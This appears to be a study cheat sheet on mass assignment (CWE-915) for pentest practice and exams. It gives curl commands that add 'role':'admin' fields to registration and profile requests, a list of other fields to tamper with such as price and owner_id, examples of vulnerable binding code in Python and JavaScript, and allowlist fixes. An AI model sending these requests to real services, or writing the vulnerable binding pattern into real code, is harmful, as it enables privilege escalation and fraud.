# Mass assignment / parameter tampering (CWE-915)

**Signs**: registration/profile/update endpoints taking JSON or forms; responses show fields you
didn't send (`role`, `isAdmin`, `credits`, `owner_id`, `verified`).

## Exploit
Add the privileged field to the request the app already makes:
```bash
curl -s -X POST $T/api/register -H 'Content-Type: application/json' \
     -d '{"username":"me","password":"x","role":"admin","isAdmin":true,"admin":1}'
curl -s -X PATCH $T/api/users/me -H 'Content-Type: application/json' -b j -d '{"role":"admin"}'
curl -s -b j -d 'name=me&role=admin&is_admin=1' $T/profile
```
Then re-login (role may be cached in session) and check the admin view.

Other tampering targets: `price`, `quantity=-1`, `discount`, `user_id`/`owner` (act on others),
`status=approved`, `email_verified=true`.

Seen in: Juice Shop (register as admin via `"role":"admin"`), many "business logic" exercises.

## Why it happens
The app copies **every field from the request body** into the model (`User(**request.json)`,
`Object.assign(user, req.body)`), so a client can set fields the form never shows: `role`,
`isAdmin`, `balance`, `owner_id`.
```python
user = User(**request.get_json())     # {"username":"x","password":"y","role":"admin"} → admin account
```
```js
Object.assign(user, req.body); await user.save();
```

## Fix
- Explicit allowlist of writable fields (DTO / serializer `fields=[…]` / `read_only_fields`); never
  bind the whole body to the model.
- Set privileged fields only in server code.

**Explain it (exam)**: "Mass assignment / improperly controlled modification of object attributes
(CWE-915): adding `"role":"admin"` to the registration JSON creates an admin because all fields
are bound to the model. Fix: allowlist the writable fields."
